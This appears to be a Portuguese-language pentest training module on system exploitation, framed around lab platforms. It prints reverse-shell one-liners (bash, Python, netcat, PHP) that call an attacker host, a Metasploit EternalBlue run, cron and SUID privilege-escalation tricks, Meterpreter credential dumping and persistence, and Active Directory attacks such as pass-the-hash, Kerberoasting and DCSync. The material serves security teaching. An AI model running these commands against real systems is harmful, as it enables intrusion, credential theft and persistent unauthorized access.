# Módulo 05 — Exploração de Sistemas

> Após comprometer um ponto de entrada, o objetivo é escalar privilégios, se mover lateralmente e manter acesso. Este módulo cobre a exploração de sistemas Linux e Windows.

---

## Objetivo do Módulo

Ao final deste módulo, você será capaz de:

- Compreender o processo de exploração (exploitation) e pós-exploração
- Escalar privilégios em sistemas Linux e Windows
- Usar o Metasploit Framework para explorar vulnerabilidades conhecidas
- Entender os fundamentos de Active Directory e seus ataques
- Manter acesso persistente em um sistema comprometido

---

## A Metodologia de Pentest

```
1. RECONHECIMENTO    → Coleta de informações (Módulo 02, 07)
2. VARREDURA         → Nmap, serviços, versões
3. ENUMERAÇÃO        → Usuários, shares, diretórios, versões exatas
4. EXPLORAÇÃO        → Usar exploits para ganhar acesso
5. PÓS-EXPLORAÇÃO    → Escalação de privilégios, persistência, movimentação lateral
6. RELATÓRIO         → Documentar tudo
```

---

## Conteúdos

### 1. Enumeração — Antes de Explorar

A enumeração profunda é o que separa bons pentestadores dos mediocres.

#### Enumeração de Serviços
```bash
# Nmap com scripts de enumeração
nmap -sV -sC -p- --open 192.168.1.10
nmap --script=smb-enum-users,smb-enum-shares 192.168.1.10
nmap --script=ftp-anon 192.168.1.10

# SMB (Windows / Samba)
smbclient -L //192.168.1.10 -N          # Lista shares sem senha
smbclient //192.168.1.10/share -N       # Conecta ao share
enum4linux -a 192.168.1.10             # Enumeração completa
crackmapexec smb 192.168.1.10          # Info rápida

# FTP
ftp 192.168.1.10
# user: anonymous / pass: (enter)

# SSH
ssh-audit 192.168.1.10                 # Algoritmos e vulnerabilidades
```

#### Enumeração Web (Antes de Explorar Serviços Web)
```bash
gobuster dir -u http://192.168.1.10 -w /usr/share/wordlists/dirb/common.txt
gobuster dns -d alvo.com -w /usr/share/wordlists/dns/subdomains-top1million-5000.txt
```

---

### 2. Exploração — Ganhar Acesso Inicial

#### Metasploit Framework
```bash
# Iniciar
msfconsole

# Buscar exploit
search eternalblue
search type:exploit platform:windows smb

# Usar exploit
use exploit/windows/smb/ms17_010_eternalblue

# Ver opções
show options
show payloads

# Configurar
set RHOSTS 192.168.1.10
set PAYLOAD windows/x64/meterpreter/reverse_tcp
set LHOST 192.168.1.5

# Executar
run
exploit
```

#### Exploits Famosos para Conhecer
| CVE/Nome | Sistema | Descrição |
|---------|---------|-----------|
| MS17-010 (EternalBlue) | Windows 7/2008 | SMB RCE — usado no WannaCry |
| MS08-067 | Windows XP/2003 | SMB clássico |
| CVE-2021-34527 (PrintNightmare) | Windows | Spooler de impressão |
| CVE-2014-6271 (Shellshock) | Linux/Bash | Bash RCE via env variables |
| CVE-2021-41773 | Apache 2.4.49 | Path traversal + RCE |
| Log4Shell (CVE-2021-44228) | Java/Log4j | JNDI injection |

#### Reverse Shell — O Objetivo Inicial
```bash
# Ouvir conexão (no Kali)
nc -lvnp 4444

# Payloads de reverse shell para diferentes linguagens
# Bash
bash -i >& /dev/tcp/192.168.1.5/4444 0>&1

# Python
python3 -c 'import socket,subprocess,os;s=socket.socket();s.connect(("192.168.1.5",4444));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call(["/bin/sh","-i"])'

# Netcat
nc -e /bin/sh 192.168.1.5 4444
rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc 192.168.1.5 4444 >/tmp/f

# PHP (para injetar em arquivos PHP)
php -r '$sock=fsockopen("192.168.1.5",4444);exec("/bin/sh -i <&3 >&3 2>&3");'
```

#### Melhorar o Shell (TTY Estável)
```bash
# Após ganhar reverse shell, melhorar para interativo completo:
python3 -c 'import pty;pty.spawn("/bin/bash")'
# Ctrl+Z
stty raw -echo; fg
export TERM=xterm
```

---

### 3. Escalação de Privilégios — Linux

O objetivo é ir de usuário comum para **root**.

#### Checklist de Escalação Linux
```bash
# 1. Quem sou eu?
id; whoami

# 2. O que posso executar como sudo?
sudo -l

# 3. Arquivos SUID (executam como dono, não como quem chamou)
find / -perm -4000 -type f 2>/dev/null

# 4. Arquivos com capabilities
getcap -r / 2>/dev/null

# 5. Cron jobs (tarefas agendadas — talvez editável)
cat /etc/crontab
ls -la /etc/cron*
crontab -l

# 6. Serviços rodando como root
ps aux | grep root

# 7. Versão do kernel (kernel exploits)
uname -a
cat /etc/os-release

# 8. Senhas em arquivos de configuração
grep -r "password" /etc/ 2>/dev/null
grep -r "passwd" /var/www/ 2>/dev/null
find / -name "*.conf" 2>/dev/null | xargs grep -l "password"

# 9. Chaves SSH
find / -name "id_rsa" 2>/dev/null
find / -name "authorized_keys" 2>/dev/null

# 10. Variáveis de ambiente
env
```

#### Técnicas Comuns de Escalação Linux

**SUDO Misconfigurado:**
```bash
# Se "sudo -l" mostrar: (ALL) NOPASSWD: /bin/vim
sudo vim -c ':!/bin/bash'
# → Você é root!

# Referência: GTFOBins tem bypass para todo binário
# https://gtfobins.github.io
```

**SUID em Binário Perigoso:**
```bash
# Se /usr/bin/find tem SUID
find . -exec /bin/sh -p \; -quit

# Se /bin/bash tem SUID
/bin/bash -p
```

**Cron Job com Script Editável:**
```bash
# /etc/crontab executa /opt/backup.sh como root a cada minuto
# E /opt/backup.sh é editável por você:
echo "bash -i >& /dev/tcp/192.168.1.5/4444 0>&1" > /opt/backup.sh
# Aguarde 1 minuto → recebe shell de root
```

**Kernel Exploit:**
```bash
uname -a
# Linux alvo 4.4.0-116-generic
# Buscar no searchsploit ou ExploitDB
searchsploit linux kernel 4.4
```

#### LinPEAS — Automatizar a Busca
```bash
# Baixar no Kali
wget https://github.com/peass-ng/PEASS-ng/releases/latest/download/linpeas.sh

# Transferir para o alvo
python3 -m http.server 8000                          # No Kali
wget http://192.168.1.5:8000/linpeas.sh              # No alvo
chmod +x linpeas.sh && ./linpeas.sh 2>/dev/null      # Executar
```

---

### 4. Escalação de Privilégios — Windows

O objetivo é ir de usuário comum para **NT AUTHORITY\SYSTEM** ou **Administrador**.

#### Checklist de Escalação Windows
```powershell
# Informações básicas
whoami /all
net user
net localgroup administrators
systeminfo

# Serviços vulneráveis
wmic service get name,displayname,pathname,startmode | findstr /i "auto" | findstr /i /v "c:\windows\\"
# Procurar UnquotedServicePath!

# Processos rodando
tasklist /SVC
Get-Process

# Patches instalados (procurar versão do SO sem patches)
wmic qfe list brief

# Credenciais salvas
cmdkey /list
dir C:\Users\*\AppData\Local\Microsoft\Credentials\

# Arquivos interessantes
dir /s /b C:\*.txt 2>nul | findstr /i pass
dir /s /b C:\*.ini 2>nul | findstr /i pass
```

#### Técnicas Comuns Windows

**Token Impersonation (via Meterpreter):**
```
meterpreter > load incognito
meterpreter > list_tokens -u
meterpreter > impersonate_token "NT AUTHORITY\\SYSTEM"
```

**PrintSpoofer / EfsPotato (SeImpersonatePrivilege):**
```powershell
# Se whoami /priv mostra SeImpersonatePrivilege:
.\PrintSpoofer.exe -i -c cmd
# → SYSTEM!
```

**AlwaysInstallElevated:**
```powershell
# Checar registro:
reg query HKLM\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
reg query HKCU\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
# Se ambos = 1 → criar MSI malicioso com msfvenom e instalar
```

#### WinPEAS — Automatizar
```powershell
.\winPEASx64.exe
```

---

### 5. Meterpreter — Pós-Exploração

Meterpreter é o shell avançado do Metasploit.

```bash
# Após explorar e obter sessão Meterpreter:
meterpreter > help                  # Todos os comandos

# Informações do sistema
meterpreter > sysinfo
meterpreter > getuid                # Usuário atual
meterpreter > getpid                # PID do processo

# Navegação
meterpreter > pwd
meterpreter > ls
meterpreter > cd C:\\Users

# Upload/Download
meterpreter > upload /tmp/tool.exe C:\\Windows\\Temp\\
meterpreter > download C:\\Users\\admin\\senha.txt /tmp/

# Escalação
meterpreter > getsystem             # Tenta escalar automaticamente

# Dump de credenciais (Windows)
meterpreter > hashdump
meterpreter > load kiwi
meterpreter > creds_all             # Mimikatz integrado

# Pivoting
meterpreter > run post/multi/recon/local_exploit_suggester
meterpreter > route add 10.10.10.0 255.255.255.0 1

# Persistência
meterpreter > run persistence -h
```

---

### 6. Active Directory — Fundamentos e Ataques

O Active Directory (AD) gerencia identidades e acessos em ambientes Windows corporativos. Comprometer o AD = comprometer a empresa inteira.

#### Conceitos Fundamentais
| Termo | Definição |
|-------|-----------|
| **Domain** | Agrupamento de objetos (usuários, computadores) |
| **Domain Controller (DC)** | Servidor que gerencia o domínio |
| **Forest** | Conjunto de domínios |
| **LDAP** | Protocolo para consultar o AD |
| **Kerberos** | Protocolo de autenticação do AD |
| **GPO** | Group Policy Objects — configurações aplicadas a computadores/usuários |
| **SPN** | Service Principal Name — identifica serviços no AD |

#### Ataques Comuns em AD

**Enumeração:**
```bash
# Com credenciais
crackmapexec smb 192.168.1.0/24 -u usuario -p senha

# BloodHound — visualiza caminhos de ataque
bloodhound-python -u usuario -p senha -d dominio.local -ns 192.168.1.10

# ldapdomaindump
ldapdomaindump -u 'DOMINIO\usuario' -p senha 192.168.1.10
```

**Pass-the-Hash:**
```bash
# Usar hash NTLM sem saber a senha em texto claro
crackmapexec smb 192.168.1.0/24 -u Administrator -H 'aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0'

# Com Impacket
impacket-psexec Administrator@192.168.1.10 -hashes ':31d6cfe0d16ae931b73c59d7e0c089c0'
```

**Kerberoasting:**
```bash
# Solicitar tickets Kerberos para contas de serviço e quebrar offline
impacket-GetUserSPNs dominio.local/usuario:senha -dc-ip 192.168.1.10 -request
# Hashes obtidos → quebrar com hashcat/john
```

**AS-REP Roasting:**
```bash
# Usuários sem pré-autenticação Kerberos
impacket-GetNPUsers dominio.local/ -dc-ip 192.168.1.10 -usersfile usuarios.txt -no-pass
```

**DCSync (se tiver permissão):**
```bash
# Simula sincronização de DC e extrai todos os hashes
impacket-secretsdump dominio.local/usuario:senha@192.168.1.10
```

---

## Exercícios Práticos

- [ ] **Exercício 1:** No Metasploitable 2, enumere todos os serviços com Nmap e explore pelo menos 3 vulnerabilidades usando Metasploit
- [ ] **Exercício 2:** No TryHackMe, complete o room [**Linux PrivEsc**](https://tryhackme.com/room/linprivesc)
- [ ] **Exercício 3:** No TryHackMe, complete o room [**Windows PrivEsc**](https://tryhackme.com/room/windows10privesc)
- [ ] **Exercício 4:** Execute o LinPEAS em uma VM alvo e interprete os resultados
- [ ] **Exercício 5:** Complete o room [**Attacktive Directory**](https://tryhackme.com/room/attacktivedirectory) no TryHackMe
- [ ] **Exercício 6:** Resolva pelo menos 5 máquinas fáceis no HackTheBox ou TryHackMe e escreva write-ups

---

## Checklist de Progresso

- [ ] Entendo as fases do pentest e o que cada uma envolve
- [ ] Uso o Metasploit para explorar vulnerabilidades conhecidas
- [ ] Configuro e recebo reverse shells em diferentes linguagens
- [ ] Executo escalação de privilégios em Linux (SUID, sudo, cron)
- [ ] Executo escalação de privilégios em Windows (token, serviços)
- [ ] Uso LinPEAS e WinPEAS e interpreto os resultados
- [ ] Entendo os conceitos básicos de Active Directory
- [ ] Realizo pelo menos Kerberoasting e Pass-the-Hash em um lab

---

## Recursos

| Recurso | Tipo | Link |
|--------|------|------|
| GTFOBins | Referência Linux PrivEsc | [gtfobins.github.io](https://gtfobins.github.io) |
| LOLBAS | Referência Windows PrivEsc | [lolbas-project.github.io](https://lolbas-project.github.io) |
| HackTricks | Referência completa | [book.hacktricks.xyz](https://book.hacktricks.xyz) |
| TryHackMe: Jr Pentester Path | Trilha | [tryhackme.com](https://tryhackme.com/path/outline/jrpenetrationtester) |
| TCM Security: Practical Ethical Hacking | Curso | [academy.tcm-sec.com](https://academy.tcm-sec.com) |
| Impacket (GitHub) | Ferramentas AD | [github.com/fortra/impacket](https://github.com/fortra/impacket) |
| BloodHound | AD Attack Paths | [github.com/BloodHoundAD/BloodHound](https://github.com/BloodHoundAD/BloodHound) |

---

**Módulo anterior:** [04 - Web Hacking](../04-web-hacking/README.md) | **Próximo módulo:** [06 - Criptografia](../06-criptografia/README.md)
